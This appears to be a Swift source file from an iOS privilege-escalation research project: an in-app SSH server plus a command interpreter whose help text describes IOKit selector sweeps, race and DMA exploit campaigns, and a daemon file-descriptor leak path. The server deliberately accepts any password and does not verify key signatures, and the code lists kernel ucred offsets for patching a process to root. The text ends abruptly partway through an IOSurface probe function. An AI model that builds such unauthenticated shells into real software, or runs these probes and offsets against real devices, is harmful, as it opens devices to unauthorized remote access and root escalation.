// SSHServer.swift — the stage-C tail of SPBY Helper: an in-app SSH server
// that hands out a shell running with whatever uid the app process has.
//
// What is real here:
//   - A complete-enough SSH-2 server (RFC 4251/4253/4254/8731): version
//     exchange, KEXINIT negotiation including the RFC 4253 §7.1
//     guessed-first-packet discard modern clients rely on,
//     curve25519-sha256 key exchange, ssh-ed25519 host key,
//     chacha20-poly1305@openssh.com AEAD, userauth, session channels
//     with window accounting, and exec/shell requests.
//   - A real /bin/sh behind the session channel, wired over pipes with
//     posix_spawn (fork*()/PTYs are not available to an iOS app, so the
//     shell has no tty — there is a line-buffered command path, not an
//     interactive terminal).
//
// Honesty boundaries (keep in sync with the lab's evidence discipline):
//   - The shell runs with the app's CURRENT uid. Until stage C's kernel
//     write primitive patches the app's ucred (cr_uid/cr_ruid/cr_svuid
//     -> 0), that uid is the app's, NOT root — and the login banner
//     reports the real getuid() at connect time. Nothing here claims
//     root that stage C has not actually delivered.
//   - Any user/password is accepted and public-key signatures are NOT
//     verified: this is a debug shell for the phone's operator and it
//     says so in the banner. It is not a security boundary.

import Foundation
import Combine
import CoreGraphics
import CoreText
import QuickLook
import UIKit
import CryptoKit
import Darwin
import IOSurface
import Network

// MARK: - SSH constants (RFC 4253 / 4254 / RFC 8731)

private enum SSH {
    // generic transport messages
    static let disconnect = 1
    static let ignore = 2
    static let unimplemented = 3
    static let debugMsg = 4
    static let serviceRequest = 5
    static let serviceAccept = 6
    static let extInfo = 7

    // key exchange
    static let kexInit = 20
    static let newKeys = 21
    static let kexdhInit = 30
    static let kexdhReply = 31

    // userauth
    static let userauthRequest = 50
    static let userauthFailure = 51
    static let userauthSuccess = 52
    static let userauthBanner = 53

    // channel protocol (RFC 4254 §5.1)
    static let globalRequest = 80
    static let requestSuccess = 81
    static let requestFailure = 82
    static let channelOpen = 90
    static let channelOpenConfirmation = 91
    static let channelOpenFailure = 92
    static let channelWindowAdjust = 93
    static let channelData = 94
    static let channelExtendedData = 95
    static let channelEof = 96
    static let channelClose = 97
    static let channelRequest = 98
    static let channelSuccess = 99
    static let channelFailure = 100

    // our single-algorithm offer: we only speak one of everything, so
    // negotiation has exactly one outcome (see kexMatchesUs(_:)).
    static let kexAlgo = "curve25519-sha256"
    static let hostKeyAlgo = "ssh-ed25519"
    static let cipherAlgo = "chacha20-poly1305@openssh.com"
    static let macAlgo = "hmac-sha2-256"   // unused with an AEAD cipher
    static let version = "SSH-2.0-SPBY_1.0"

    static let maxPacketLength = 32768     // safety cap for parsed packets
}

// MARK: - Wire encoding helpers (RFC 4251)

/// Outgoing SSH packet builder.
private struct SSHPacket {
    private(set) var data = Data()

    mutating func u8(_ v: UInt8) { data.append(v) }
    mutating func u32(_ v: UInt32) {
        data.append(UInt8((v >> 24) & 0xFF))
        data.append(UInt8((v >> 16) & 0xFF))
        data.append(UInt8((v >> 8) & 0xFF))
        data.append(UInt8(v & 0xFF))
    }
    mutating func str(_ s: Data) {
        u32(UInt32(s.count))
        data.append(s)
    }
    mutating func str(_ s: String) { str(Data(s.utf8)) }
    mutating func raw(_ d: Data) { data.append(d) }

    /// SSH "mpint" (RFC 4251 §5): unsigned, leading zero bytes stripped, a
    /// single leading 0x00 prepended when the high bit would be set.
    mutating func mpint(_ raw: Data) {
        var d = Data(raw)
        while d.count > 1 && d.first == 0 { d.removeFirst() }
        if let f = d.first, f & 0x80 != 0 { d = Data([0]) + d }
        str(d)
    }
}

/// Incoming SSH message reader.
private struct SSHBuffer {
    private let data: [UInt8]
    private var idx = 0

    init(_ d: Data) { data = [UInt8](d) }

    var isEmpty: Bool { idx >= data.count }

    mutating func u8() throws -> UInt8 {
        guard idx + 1 <= data.count else { throw SSHError.badPacket }
        idx += 1
        return data[idx - 1]
    }
    mutating func u32() throws -> UInt32 {
        guard idx + 4 <= data.count else { throw SSHError.badPacket }
        var v: UInt32 = 0
        for i in 0..<4 { v = (v << 8) | UInt32(data[idx + i]) }
        idx += 4
        return v
    }
    mutating func string() throws -> Data {
        let n = try u32()
        guard idx + Int(n) <= data.count else { throw SSHError.badPacket }
        defer { idx += Int(n) }
        return Data(data[idx..<idx + Int(n)])
    }
    mutating func text() throws -> String {
        String(data: try string(), encoding: .utf8) ?? ""
    }
    mutating func boolean() throws -> Bool { try u8() != 0 }
    mutating func skip(_ n: Int) { idx += n }
}

private enum SSHError: Error {
    case badPacket
    case crypto(String)
    case spawn(String)
}

// MARK: - The /bin/sh behind a session channel (pipes + posix_spawn)

/// What a session channel talks to. ShellProcess is a real /bin/sh over
/// pipes; BuiltinShell is the in-process interpreter used when the iOS
/// sandbox denies posix_spawn (EPERM) — keep the surface identical.
private protocol ShellLike: AnyObject {
    var isAlive: Bool { get }
    var onData: ((Data) -> Void)? { get set }
    var onExit: ((Int32) -> Void)? { get set }
    func write(_ data: Data)
    func shutdownStdin()
    func terminate()
}

/// A /bin/sh wired over pipes. No PTY: forkpty()/fork() are not available
/// to an iOS app, so there is no job control and no tty — only
/// stdin/stdout/stderr (stderr merged into stdout) over pipes.
private final class ShellProcess: ShellLike {
    private(set) var pid: pid_t = -1
    private var stdinFD: Int32 = -1
    private var stdoutFD: Int32 = -1
    private let cond = NSCondition()
    private var pending = Data()
    private var stdinClosed = false

    /// Merged stdout+stderr chunks.
    var onData: ((Data) -> Void)?
    var onExit: ((Int32) -> Void)?

    var isAlive: Bool { stdoutFD >= 0 }

    func spawn(command: String?) throws {
        var stdinPipe: [Int32] = [0, 0]
        var stdoutPipe: [Int32] = [0, 0]
        guard pipe(&stdinPipe) == 0, pipe(&stdoutPipe) == 0 else {
            throw SSHError.spawn("pipe failed (errno \(errno))")
        }

        var fileActions: posix_spawn_file_actions_t?
        posix_spawn_file_actions_init(&fileActions)
        posix_spawn_file_actions_adddup2(&fileActions, stdinPipe[0], 0)
        posix_spawn_file_actions_adddup2(&fileActions, stdoutPipe[1], 1)
        posix_spawn_file_actions_adddup2(&fileActions, stdoutPipe[1], 2)

        var argv = ["/bin/sh"]
        if let cmd = command, !cmd.isEmpty { argv += ["-c", cmd] }

        var pidValue: pid_t = -1
        var spawned: Int32 = -1
        argv.withUnsafeBufferPointer { argBuf in
            var cStrings: [UnsafeMutablePointer<CChar>?] =
                argBuf.map { strdup($0) }
            cStrings.append(nil)
            defer { cStrings.forEach { if let p = $0 { free(p) } } }
            var envp: [UnsafeMutablePointer<CChar>?] = [nil]
            spawned = posix_spawn(&pidValue, "/bin/sh", &fileActions, nil,
                                  cStrings, envp)
            envp.removeAll()
        }
        posix_spawn_file_actions_destroy(&fileActions)

        // Child ends are consumed by the spawned sh.
        close(stdinPipe[0])
        close(stdoutPipe[1])
        stdinFD = stdinPipe[1]
        stdoutFD = stdoutPipe[0]

        if spawned != 0 {
            throw SSHError.spawn("posix_spawn failed: \(spawned)")
        }
        pid = pidValue

        // Feed stdin from a writer thread (never block the SSH queue).
        Thread { [weak self] in
            while let s = self {
                s.cond.lock()
                while s.pending.isEmpty && !s.stdinClosed { s.cond.wait() }
                if s.pending.isEmpty {
                    s.cond.unlock()
                    return
                }
                let chunk = s.pending
                s.pending.removeAll()
                s.cond.unlock()

                var off = 0
                while off < chunk.count {
                    let n = chunk.withUnsafeBytes { ptr in
                        Darwin.write(s.stdinFD, ptr.baseAddress! + off, chunk.count - off)
                    }
                    if n <= 0 { return }
                    off += n
                }
            }
        }.start()

        // One reader thread for merged stdout+stderr, then waitpid.
        Thread { [weak self] in
            guard let s = self else { return }
            var buf = [UInt8](repeating: 0, count: 65536)
            while true {
                let n = Darwin.read(s.stdoutFD, &buf, buf.count)
                if n <= 0 { break }
                s.onData?(Data(buf[0..<n]))
            }
            close(s.stdoutFD)
            s.stdoutFD = -1
            var status: Int32 = 0
            waitpid(s.pid, &status, 0)
            // Darwin wait macros are function-like C macros — decode manually:
            // exited iff (status & 0x7f) == 0, exit code then (status >> 8)
            // & 0xff; else signal was (status & 0x7f).
            let code: Int32 = (status & 0x7F) == 0
                ? (status >> 8) & 0xFF
                : 128 + (status & 0x7F)
            s.onExit?(code)
        }.start()
    }

    func write(_ data: Data) {
        cond.lock()
        pending.append(data)
        cond.unlock()
        cond.signal()
    }

    func shutdownStdin() {
        cond.lock()
        stdinClosed = true
        cond.unlock()
        cond.signal()
        if stdinFD >= 0 { close(stdinFD); stdinFD = -1 }
    }

    func terminate() {
        shutdownStdin()
        if pid > 0 { kill(pid, SIGTERM) }
    }
}

// MARK: - libproc bridge (not exposed to Swift; declare the C symbols)

/// libproc.h lives outside the Swift Darwin overlay, so bridge the two
/// calls BuiltinShell needs. Symbols resolve from libsystem at link time.
@_silgen_name("proc_listallpids")
private func c_proc_listallpids(_ buffer: UnsafeMutablePointer<pid_t>?,
                                _ size: Int32) -> Int32

@_silgen_name("proc_pidinfo")
private func c_proc_pidinfo(_ pid: pid_t, _ flavor: Int32, _ arg: UInt64,
                            _ buffer: UnsafeMutableRawPointer,
                            _ size: Int32) -> Int32

private let PROC_PIDT_SHORTBSDINFO: Int32 = 13

/// Mirror of struct proc_bsdshortinfo (libproc.h): 8 × uint32 then
/// char pbsd_comm[MAXCOMLEN==16]. PROC_PIDSHORTBSDINFO_SIZE == 48.
private struct proc_bsdshortinfo {
    var pbsd_pid: UInt32 = 0
    var pbsd_ppid: UInt32 = 0
    var pbsd_pgid: UInt32 = 0
    var pbsd_ruid: UInt32 = 0
    var pbsd_rgid: UInt32 = 0
    var pbsd_svuid: UInt32 = 0
    var pbsd_svgid: UInt32 = 0
    var pbsd_rfu: UInt32 = 0
    var pbsd_comm: (CChar, CChar, CChar, CChar, CChar, CChar, CChar, CChar,
                    CChar, CChar, CChar, CChar, CChar, CChar, CChar, CChar)
        = (0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
}

/// The iOS container sandbox denies posix_spawn of platform binaries
/// (posix_spawn("/bin/sh") → EPERM), so until stage C restores exec this
/// interpreter services the session channel with Darwin APIs only — no
/// fork, no exec. Honest by construction: it can only read what the app's
/// sandbox can read, and `uid0` reports the real setuid(0) outcome.
///
/// Deliberately NOT private: the same interpreter backs the app's in-app
/// console (see `consoleOutput(_:)`). One command surface, two front ends —
/// the SSH channel and the Console tab — so a diagnostic cannot drift between
/// what the button runs and what the shell runs.
final class BuiltinShell: ShellLike {
    private(set) var isAlive = true
    var onData: ((Data) -> Void)?
    var onExit: ((Int32) -> Void)?
    var onHit:  ((Int) -> Void)?
    var onRoot: (() -> Void)?

    private let work = DispatchQueue(label: "spby.ssh.builtin")
    private var stdinBuffer = Data()
    private var stdinClosed = false
    private var exited = false
    private var cwd = FileManager.default.currentDirectoryPath

    private static let helpText = """
        built-in commands (no /bin/sh on iOS: sandbox EPERM):
          help              this text
          id | whoami       real uid/gid of the app process
          uid0              honest setuid(0) probe + what root requires
          uname [-a]        kernel identification
          pwd | cd DIR      working directory
          ls [-l] [DIR]     directory listing
          cat FILE...       print files (sandbox-readable only)
          ps                process list (sysctl KERN_PROC)
          probe [NAME]      IOKit service reachability probe (§3.1 recon)
          probe -types N... sweep IOServiceOpen types 0-7 per service
          probe -methods NAME [TYPE]
                            sweep the user client's external-method
                            selectors 0..<40 (empty-arg discovery)
          probe -mjpeg [TYPE]
                            exact-shape dispatch against AppleJPEGDriver's
                            10 decoded 2022-dispatch selectors (0..9)
          probe -dcpwire    test whether IOSurface backing pages survive
                            madvise(MADV_DONTNEED) (DCP stale-map path probe)
          probe -surfoext   test whether IOSurface with kIOSurfaceMemoryRegion
                            (external anon-mmap backing) keeps pages wired
          surfoext          same as 'probe -surfoext' (no flag parsing needed)
          race [IT] [RD] [metal|classic|purgeable|volatile|poolflush|pref|pressure|pressureios]
                            §4C/§6 exploit-core campaign on-device; the mode
                            picks the fire path + §4B stale-formation attempt
                            (default metal = GPU blit through AGX on our own
                            purgeable-released buffer)
          ioscall [SEL] [sync|async] [w0] [w1] [w2]
                            call IOSurfaceRootUserClient selector SEL (default 5)
                            with a 24-byte struct; sel 5 is the app-reachable arm
                            of the IOSurface 27.2 not-ready fix
          jpeg              test JPEG DMA selectors after stage C ent patch
                            (s8=0xe00002bc→ent-gate bit clear; s8=CannotLock/0→gate reached)
          jrace [IT] [RD] [unmap|dontneed|freereusable|pressure|dontneed-dst]
                            §4B/§4E JPEG campaign: real s1 DMA submissions off
                            AppleJPEGDriver with OUR frames; the §4B reclaim
                            happens under a mapping the driver already took
          bgrace [ITERS]    §4B raw single-shot probe (s1-acquire → DONTNEED →
                            churn → re-fire); use `jrace` for full attribution
          madvprobe         §4B reclaim-primitive matrix: which madvise primitive
                            actually returns a frame while the VA stays valid
          tracetail [N]     last N lines of the crash-surviving race trace
          reuseprobe [FREE] [SCAN]
                            §4B recycling depth: release FREE canary frames, then
                            fault SCAN frames and report the first index the
                            canary comes back at (how deep our frames sit)
          sysctl NAME       read a sysctl value
          selftest          in-app console bridge health check (safe, read-only)
          dyld [FILTER...]  loaded-image inventory (default: metal/compil/gpu/agx/llvm)
                            answers 'does this work happen in MY process?' — the
                            check that invalidated the Metal compiler as a foothold
          fdleak [PATH] [PROBE...]
                            CVE-2026-112706 path: ask
                            com.apple.coremedia.mediaplaybackd.bytestream.xpc to
                            open an absolute path with the DAEMON's credentials
                            and vend back the descriptor. Runs the control (our
                            own open(), must be EPERM) first, then the handshake,
                            then boundary probes.
          env | echo ...    environment / echo
          exit              close the channel
        Root (uid 0) requires stage C's kernel-write ucred patch.
        """

    /// exec request: run one command, then exit. shell request: announce,
    /// then read commands line-by-line from stdin until EOF or "exit".
    func run(command: String?) {
        work.async { [weak self] in
            guard let self = self else { return }
            if let cmd = command, !cmd.isEmpty {
                self.execute(cmd)
                if self.isAlive { self.finish() }
            } else {
                self.emit("SPBY built-in shell (no /bin/sh: sandbox EPERM; type 'help')\n")
            }
        }
    }

    func write(_ data: Data) {
        work.async { [weak self] in
            guard let self = self, self.isAlive else { return }
            self.stdinBuffer.append(data)
            self.drainLines()
        }
    }

    func shutdownStdin() {
        work.async { [weak self] in
            guard let self = self else { return }
            self.stdinClosed = true
            if self.stdinBuffer.isEmpty { self.finish() }
        }
    }

    func terminate() {
        work.async { [weak self] in self?.finish() }
    }

    // MARK: internals — all state confined to `work`

    private func drainLines() {
        while let nl = stdinBuffer.firstIndex(of: 0x0A) {
            let lineData = stdinBuffer.subdata(in: stdinBuffer.startIndex..<nl)
            stdinBuffer.removeSubrange(stdinBuffer.startIndex...nl)
            guard let line = String(data: lineData, encoding: .utf8) else { continue }
            if line.trimmingCharacters(in: .whitespaces) == "exit" {
                finish()
                return
            }
            execute(line)
            guard isAlive else { return }
            emit("spby(no-tty)> ")
        }
        if stdinClosed && stdinBuffer.isEmpty { finish() }
    }

    private func finish() {
        guard !exited else { return }
        exited = true
        isAlive = false
        onExit?(0)
    }

    // MARK: In-app console bridge

    /// When set, `emit` accumulates into `captureBuffer` instead of writing to
    /// the SSH channel. This is what lets the UI reuse the whole command
    /// surface without a socket: the interpreter is unchanged, only the sink
    /// moves.
    private var capturing = false
    private var captureBuffer = ""

    /// Run one built-in command line and return everything it wrote.
    /// Serialised by the caller (`ShellBridge` runs it on its own queue), and
    /// safe to call with no SSH session present.
    ///
    /// RE-ENTRANT: state is saved and restored around the call, so a command
    /// that itself invokes the bridge (the `selftest` command does, to exercise
    /// this exact path) does not clobber the outer capture.
    func consoleOutput(_ line: String) -> String {
        let savedFlag = capturing
        let savedBuf = captureBuffer
        capturing = true
        captureBuffer = ""
        for cmd in line.split(separator: "\n") {
            execute(String(cmd))
        }
        let out = captureBuffer
        capturing = savedFlag
        captureBuffer = savedBuf
        return out
    }

    private func emit(_ text: String) {
        if capturing {
            captureBuffer += text
            return
        }
        onData?(Data(text.utf8))
    }

    private func execute(_ line: String) {
        let parts = tokenize(line)
        guard !parts.isEmpty else { return }
        let out: String
        switch parts[0] {
        case "help": out = Self.helpText + "\n"
        case "id": out = cmdID()
        case "whoami": out = pwName(getuid()) + "\n"
        case "uid0": out = cmdUID0()
        case "uname": out = cmdUname(args: Array(parts.dropFirst()))
        case "pwd": out = cwd + "\n"
        case "cd":
            let target = parts.count > 1 ? resolve(parts[1]) : pwDir()
            var isDir: ObjCBool = false
            if FileManager.default.fileExists(atPath: target, isDirectory: &isDir),
               isDir.boolValue {
                cwd = target
                out = ""
            } else {
                out = "cd: \(target): not a directory\n"
            }
        case "ls": out = cmdLS(args: Array(parts.dropFirst()))
        case "cat": cmdCat(args: Array(parts.dropFirst())); return
        case "ps": out = cmdPS()
        case "ent": out = cmdEntitlements()
        case "probe": out = cmdProbe(args: Array(parts.dropFirst()))
        case "surfoext": out = cmdProbe(args: ["-surfoext"])
        case "race": out = cmdRace(args: Array(parts.dropFirst()))
        case "ave": out = cmdAVE(args: Array(parts.dropFirst()))
        case "jpeg": out = cmdJPEG(args: Array(parts.dropFirst()))
        case "ioscall": out = cmdIOSCall(args: Array(parts.dropFirst()))
        case "iosrace": out = cmdIOSRace(args: Array(parts.dropFirst()))
        case "metalfuzz": out = cmdMetalFuzz(args: Array(parts.dropFirst()))
        case "metalblit": out = cmdMetalBlit(args: Array(parts.dropFirst()))
        case "agxfuzz": out = cmdAGXFuzz(args: Array(parts.dropFirst()))
        case "svclookup": out = cmdSvcLookup(args: Array(parts.dropFirst()))
        case "fontprobe": out = cmdFontProbe(args: Array(parts.dropFirst()))
        case "mtshader": out = cmdMTShader(args: Array(parts.dropFirst()))
        case "mtfuzz": out = cmdMTFuzz(args: Array(parts.dropFirst()))
        case "dyld": out = cmdDyld(args: Array(parts.dropFirst()))
        case "fdleak": out = cmdFdLeak(args: Array(parts.dropFirst()))
        case "cmop": out = cmdCMOp(args: Array(parts.dropFirst()))
        case "cmsweep": out = cmdCMSweep(args: Array(parts.dropFirst()))
        case "cmraw": out = cmdCMRaw(args: Array(parts.dropFirst()))
        case "cmkey": out = cmdCMKey(args: Array(parts.dropFirst()))
        case "writefile": out = cmdWriteFile(args: Array(parts.dropFirst()))
        case "docdir": out = cmdDocDir(Array(parts.dropFirst()))
        case "pdfdraw": out = cmdPDFDraw(args: Array(parts.dropFirst()))
        case "pdfpreview": out = cmdPDFPreview(args: Array(parts.dropFirst()))
        case "qltest": out = cmdQLTest(args: Array(parts.dropFirst()))
        case "vtprobe": out = VTProbe.run(slices: parts.count > 1 ? (Int(parts[1]) ?? 1) : 1)
            .joined(separator: "\n") + "\n"
        case "fuzzsvc": out = cmdFuzzSvc(args: Array(parts.dropFirst()))
        case "jrace": out = cmdJRace(args: Array(parts.dropFirst()))
        case "bgrace": out = cmdBGRace(args: Array(parts.dropFirst()))
        case "madvprobe": out = cmdMadvProbe(args: Array(parts.dropFirst()))
        case "tracetail": out = cmdTraceTail(args: Array(parts.dropFirst()))
        case "reuseprobe": out = cmdReuseProbe(args: Array(parts.dropFirst()))
        case "selftest": out = cmdSelfTest()
        case "sysctl": out = cmdSysctl(args: Array(parts.dropFirst()))
        case "env":
            out = ProcessInfo.processInfo.environment
                .map { "\($0.key)=\($0.value)" }.sorted().joined(separator: "\n") + "\n"
        case "echo": out = parts.dropFirst().joined(separator: " ") + "\n"
        case "quit": finish(); return
        default:
            out = "builtin: unknown command '\(parts[0])' (try 'help')\n"
        }
        if !out.isEmpty { emit(out) }
    }

    private func cmdID() -> String {
        let uid = getuid(), euid = geteuid(), gid = getgid()
        var s = "uid=\(uid)(\(pwName(uid))) euid=\(euid)(\(pwName(euid))) " +
                "gid=\(gid)(\(grName(gid)))\n"
        if uid != 0 {
            s += "(not root — stage C's kernel-write ucred patch has not landed)\n"
        }
        return s
    }

    /// The honest root probe: setuid(0) from a mobile process fails on
    /// iOS 27.x (the kernel denies it without the ucred patch). Reports
    /// the REAL outcome and what is missing — no fake success.
    private func cmdUID0() -> String {
        let before = getuid()
        let rc = setuid(0)
        if rc == 0 && getuid() == 0 {
            return "uid \(before) → 0 — the ucred patch is live\n"
        }
        let err = String(cString: strerror(errno))
        return """
            setuid(0) → rc=\(rc), errno=\(errno) (\(err)); getuid() still \(getuid())
            On iOS 27.x a mobile process cannot setuid(0) from userspace. Root here
            requires the stage-C kernel write primitive to patch this proc's ucred
            (proc →+0x18→ p_proc_ro →+0x28→ p_ucred; cr_uid +0x18 / cr_ruid +0x1c /
            cr_svuid +0x20 → 0 — offsets_27.0.1.json). The primitive is the open
            research milestone (§4E), not a flag we can flip from userspace.
            """
            .appending("\n")
    }

    private func cmdUname(args: [String]) -> String {
        func s(_ name: String) -> String {
            var size = 0
            guard sysctlbyname(name, nil, &size, nil, 0) == 0, size > 0 else { return "?" }
            var buf = [UInt8](repeating: 0, count: size)
            guard sysctlbyname(name, &buf, &size, nil, 0) == 0 else { return "?" }
            return String(decoding: buf.prefix(size).filter { $0 != 0 }, as: UTF8.self)
        }
        // sysctlbyname instead of raw utsname offsets — the utsname char
        // arrays come back mangled through the Swift tuple import.
        if args.contains("-a") {
            return "\(s("kern.ostype")) \(s("kern.hostname")) \(s("kern.osrelease")) " +
                   "\(s("kern.version")) \(s("hw.machine"))\n"
        }
        return s("kern.ostype") + "\n"
    }

    private func cmdLS(args: [String]) -> String {
        let fm = FileManager.default
        let long = args.contains("-l")
        let path = resolve(args.first { !$0.hasPrefix("-") } ?? ".")
        // opendir() first: it sets errno on failure, whereas
        // FileManager.contentsOfDirectory throws an NSError and leaves
        // errno untouched — the old message could print a stale "(errno 0)"
        // for a directory that plainly does not exist.
        guard let dir = opendir(path) else {
            return "ls: \(path): \(String(cString: strerror(errno)))\n"
        }
        closedir(dir)
        guard let entries = try? fm.contentsOfDirectory(atPath: path) else {
            return "ls: \(path): cannot enumerate directory\n"
        }
        let names = entries.sorted()
        if !long {
            return names.isEmpty ? "" : names.joined(separator: "\n") + "\n"
        }
        let df = DateFormatter()
        df.dateFormat = "MMM d HH:mm"
        df.locale = Locale(identifier: "en_US_POSIX")
        var lines: [String] = []
        for name in names {
            let full = path + "/" + name
            guard let attrs = try? fm.attributesOfItem(atPath: full) else { continue }
            let type = attrs[.type] as? FileAttributeType ?? .typeUnknown
            let perms = (attrs[.posixPermissions] as? Int) ?? 0
            let size = (attrs[.size] as? Int) ?? 0
            let date = (attrs[.modificationDate] as? Date) ?? Date()
            let typeChar: String
            switch type {
            case .typeDirectory: typeChar = "d"
            case .typeSymbolicLink: typeChar = "l"
            default: typeChar = "-"
            }
            var mode = typeChar
            for shift in [6, 3, 0] {
                let tri = (perms >> shift) & 0o7
                mode += (tri & 4 != 0 ? "r" : "-") + (tri & 2 != 0 ? "w" : "-") +
                        (tri & 1 != 0 ? "x" : "-")
            }
            lines.append("\(mode) \(String(format: "%8d", size)) \(df.string(from: date)) \(name)")
        }
        return lines.isEmpty ? "" : lines.joined(separator: "\n") + "\n"
    }

    private func cmdCat(args: [String]) {
        guard !args.isEmpty else { emit("cat: missing file operand\n"); return }
        for arg in args {
            let path = resolve(arg)
            // open() first for an accurate errno; FileHandle(forReadingAtPath:)
            // returns nil without setting errno.
            let fd = open(path, O_RDONLY)
            guard fd >= 0 else {
                emit("cat: \(path): \(String(cString: strerror(errno)))\n")
                continue
            }
            // Not a failable initializer on this SDK: fd ownership passes to
            // the FileHandle, and the `defer` below closes it.
            let fh = FileHandle(fileDescriptor: fd, closeOnDealloc: false)
            defer { try? fh.close() }
            var total = 0
            while isAlive, total < 512 * 1024 {
                guard let chunk = try? fh.read(upToCount: 65536), !chunk.isEmpty else { break }
                onData?(chunk)
                total += chunk.count
            }
        }
    }

    private func cmdPS() -> String {
        // sysctl(KERN_PROC_ALL) is EPERM inside the app container; use the
        // libproc enumeration instead.
        let bufCount = 4096
        var pids = [pid_t](repeating: 0, count: bufCount)
        let n = c_proc_listallpids(&pids, Int32(bufCount * MemoryLayout<pid_t>.stride))
        guard n > 0 else {
            return "ps: process list unavailable (errno \(errno) — the container " +
                   "sandbox denies process enumeration; readable after stage C)\n"
        }
        let sorted = pids.prefix(Int(n)).sorted()
        var lines: [String] = []
        // libproc caps the result at the buffer size; say so rather than
        // silently presenting a short list as the whole process table.
        if Int(n) >= bufCount {
            lines.append("ps: process table larger than the \(bufCount)-entry " +
                         "buffer — list truncated")
        }
        lines.append("    PID    UID  COMMAND")
        for pid in sorted {
            var bsd = proc_bsdshortinfo()
            let ok = c_proc_pidinfo(pid, PROC_PIDT_SHORTBSDINFO, 0, &bsd,
                                    Int32(MemoryLayout<proc_bsdshortinfo>.size))
            let uid: UInt32 = ok == Int32(MemoryLayout<proc_bsdshortinfo>.size)
                ? bsd.pbsd_ruid : 9999
            lines.append(String(format: "%6d %6d  %@", pid, uid, cstr(bsd.pbsd_comm)))
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// §3.1 reachability probe [O-in-the-making]: can THIS app container see
    /// (IOServiceGetMatchingService) and open (IOServiceOpen type 0) the
    /// service stacks BYPASS_DESIGN §3.1 rides? Its open item is verbatim:
    /// "client reachability from an arbitrary app is unproven until it is
    /// named" — this names it empirically, reporting the REAL return codes,
    /// whatever they are. Read-only: every handle opened is closed at once.
    /// Reached via dlopen/dlsym (same philosophy as the libproc bridge above:
    /// no bridging header; IOKit's iOS header surface is not app-facing).
    private func cmdEntitlements() -> String {
        // Dump our own process entitlements (AMFI's view at exec time) via
        // SecTaskCopyValueForEntitlement — verifies whether the injected
        // com.apple.applejpegdriver.* keys survived signing/provisioning.
        guard let d = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY),
              let fCreate = dlsym(d, "SecTaskCreateFromSelf"),
              let fCopy = dlsym(d, "SecTaskCopyValueForEntitlement") else {
            return "ent: Security framework symbols missing\n"
        }
        typealias CreateFn = @convention(c) (CFAllocator?, AnyObject?) -> AnyObject?
        typealias CopyFn = @convention(c) (AnyObject, CFString) -> CFTypeRef?
        let create = unsafeBitCast(fCreate, to: CreateFn.self)
        let copy = unsafeBitCast(fCopy, to: CopyFn.self)
        guard let task = create(kCFAllocatorDefault, nil) else { return "ent: SecTaskCreateFromSelf failed\n" }
        var out = "ent (SecTask view of self):\n"
        for key in ["com.apple.applejpegdriver.ajpegtestapp",
                    "com.apple.applejpegdriver.poweron",
                    "get-task-allow",
                    "application-identifier"] {
            if let v = copy(task, key as CFString) {
                out += "  \(key) = \(v)\n"
            } else {
                out += "  \(key) = (absent)\n"
            }
        }
        return out
    }

    private func cmdProbe(args: [String]) -> String {
        var sweep = false
        var methods = false
        var mjpeg = false
        var dcpwire = false
        var names = args
        if let i = names.firstIndex(of: "-types") {
            sweep = true
            names.remove(at: i)
        }
        if let i = names.firstIndex(of: "-methods") {
            methods = true
            names.remove(at: i)
        }
        if let i = names.firstIndex(of: "-mjpeg") {
            methods = true
            mjpeg = true
            names.remove(at: i)
            // probe -mjpeg [TYPE] — a bare numeric arg is the type, not the name
            if let t = names.first, UInt32(t) != nil {
                names[0] = "AppleJPEGDriver"
                if names.count == 1 { names.append(t) }
            }
        }
        if let i = names.firstIndex(of: "-dcpwire") {
            dcpwire = true
            names.remove(at: i)
        }
        var surfoext = false
        if let i = names.firstIndex(of: "-surfoext") {
            surfoext = true
            names.remove(at: i)
        }
        let candidates = names.isEmpty ? [
            "AppleT8110DART",        // class of every §3.1 dart-* instance
            "AGXAccelerator",        // sgx — the 27.2 negative-control stack
            "AppleAVD",              // dart-avd: VideoToolbox decode sessions
            "H11ANEIn",              // dart-ane  (correct name; "AppleANE" = wrong)
            "AppleJPEGDriver",       // dart-jpeg0/1
            "AppleH13CamIn",         // dart-isp  (correct name; "AppleISP" = wrong)
            "IOMobileFramebuffer",   // dart-dcp
            "AppleUSBHostController" // dart-usb — the §3.1 PRIMARY candidate
        ] : names
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "probe: dlopen IOKit failed (errno \(errno))\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_") else {
            return "probe: IOKit symbols missing via dlsym\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c)
            (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to: (@convention(c)
            (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to: (@convention(c)
            (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c)
            (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        /// signed kern_return → unsigned 32-bit hex + common IOKit names
        /// (two's-complement decode, e.g. -0x1ffffd3e → 0xe00002c2).
        func kern(_ k: Int32) -> String {
            let u = UInt32(bitPattern: k)
            switch u {
            case 0: return "0x0(success)"
            case 0xE00002C0: return "0xe00002c0(NoDevice)"
            case 0xE00002C1: return "0xe00002c1(NotPrivileged)"
            case 0xE00002C2: return "0xe00002c2(BadArgument)"
            case 0xE00002C6: return "0xe00002c6(StillOpen)"
            case 0xE00002C7: return "0xe00002c7(Unsupported)"
            default: return "0x" + String(u, radix: 16)
            }
        }
        if dcpwire {
            // Probe whether IOSurface backing pages are wired (like Metal noCopy)
            // or can be freed via madvise(MADV_DONTNEED).  Calls via dlopen so
            // SSHServer.swift needs no IOSurface import.
            guard let fwk = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY)
            else { return "probe -dcpwire: dlopen IOSurface failed\n" }
            typealias CreateFn = @convention(c) (CFDictionary) -> UnsafeMutableRawPointer?
